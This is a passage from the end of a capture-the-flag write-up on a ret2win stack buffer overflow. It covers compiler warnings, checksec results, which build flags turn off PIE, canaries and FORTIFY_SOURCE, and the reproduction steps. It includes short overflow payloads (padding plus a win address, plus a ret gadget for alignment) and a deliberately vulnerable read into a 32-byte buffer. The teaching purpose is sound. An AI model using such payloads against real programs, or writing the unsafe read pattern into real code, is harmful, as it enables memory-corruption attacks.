chall.c:19:5: warning: ‘read’ writing 256 bytes into a region of size 32 overflows the destination [-Wstringop-overflow=]
   19 |     read(0, buf, 0x100);
      |     ^~~~~~~~~~~~~~~~~~~
chall.c:14:10: note: destination object ‘buf’ of size 32
   14 |     char buf[32];
      |          ^~~
In file included from chall.c:4:
/usr/include/unistd.h:371:16: note: in a call to function ‘read’ declared with attribute ‘access (write_only, 2, 3)’
  371 | extern ssize_t read (int __fd, void *__buf, size_t __nbytes) __wur
      |                ^~~~
```

The compiler detects the overflow statically. The binary still builds (a warning, not an error), which is how such bugs ship.

What the flags do, checked against a build of the same source without them (`gcc -O0 -o chall_hard chall.c`):

```text
$ pwn checksec ./chall_hard
[*] '/tmp/ret2win/hard/chall_hard'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

- `-no-pie` turns off **PIE** (`PIE enabled` → `No PIE (0x400000)`; `readelf -h` shows `DYN` → `EXEC`). Ubuntu's gcc defaults to `-pie` and, with it, `-z now`, so dropping PIE also takes RELRO from Full back to Partial. Neither RELRO level matters here: the GOT is never touched.
- `-fno-stack-protector` turns off the **stack canary** (`Canary found` → `No canary found`; the two `__stack_chk_fail` references disappear from the symbol table). Ubuntu's gcc defaults to `-fstack-protector-strong`.
- `-O0` keeps the frame layout simple (`buf` at `rbp-0x20`, `leave; ret`). It also keeps Ubuntu's default `_FORTIFY_SOURCE` out of the way: that protection is only wired in when gcc optimises. Build the same source with `-O2` and `read` becomes `__read_chk`, which checks the size at runtime and aborts before any return address is used, even for an exact ret2win payload:

  ```text
  $ gcc -O2 -no-pie -fno-stack-protector -o chall_o2 chall.c
  $ python3 -c "import sys; sys.stdout.buffer.write(b'A'*40 + (0x401230).to_bytes(8, 'little'))" | ./chall_o2
  Welcome to Return to Sender!
  Name: *** buffer overflow detected ***: terminated
  $ echo $?
  134
  ```

  (The `-O2` build prints warnings of its own, among them `call to ‘__read_chk_warn’ declared with attribute warning: read called with bigger length than size of the destination buffer`. `0x401230` is `win` in that build; 134 is 128 + 6, `SIGABRT`. Compiling with `-D_FORTIFY_SOURCE=0` restores the plain `read@plt`.)
- **NX stays on**: `GNU_STACK` is `RW`, the linker default, so the stack is not executable. The exploit never needs it to be.
- **ASLR stays on** for the stack, libc and heap (`/proc/sys/kernel/randomize_va_space` is `2` here). It is irrelevant because the only address in the payload is in the non-PIE binary.

Two details in the source make the writeup reproducible. `setvbuf(stdout, NULL, _IONBF, 0)` disables stdio buffering so the `Name: ` prompt reaches a pipe or socket immediately; without that line, the same `recvuntil(b"Name: ")` under pwntools times out and returns `b''`, because a prompt without a newline just sits in the buffer. And `exit(0)` in `win` ends the process cleanly instead of returning into whatever follows the payload on the stack.

Reproduce: put `chall.c` and `solve.py` in one directory, build with the command above, run `python3 solve.py`. The addresses (`0x4011b6`, `0x40101a`) are fixed by `-no-pie` and the exact source; a different gcc may lay the functions out differently, so re-run `nm chall | grep win` after building. The stack addresses in the gdb transcripts (`0x7fffffffd398` and its neighbours) will differ on your machine: gdb turns ASLR off, but where the stack starts still depends on the program's path and the environment variables. The `$rsp % 16` values and the distances between addresses stay the same, and those are what the offset and alignment checks rely on.

#### The `system()` variant used for the alignment crash
Same file with the body of `win` replaced:

```c
void win(void) {
    system("/bin/cat flag.txt");
    exit(0);
}
```

```text
$ printf 'flag{r3turn_t0_s3nd3r_r3t2w1n_2024}\n' > flag.txt
$ gcc -O0 -no-pie -fno-stack-protector -o chall_sys chall_sys.c
$ nm chall_sys | grep ' win$'
00000000004011d6 T win
```

(The build prints the same `-Wstringop-overflow` warning as the main build.)

Same offset (40), `win` at `0x4011d6`, and the plain payload `b'A'*40 + p64(0x4011d6)` is what produced the `movaps` crash in [Stack Alignment](#stack-alignment). With `b'A'*40 + p64(0x40101a) + p64(0x4011d6)` it prints the flag and exits 0.

---

**Completion Time**: `1 hour`
**Team Size**: `1 member`
**First Blood**: `NO`
**Published**: `2024-01-15`

---

**Last Updated:** 2026-12-01
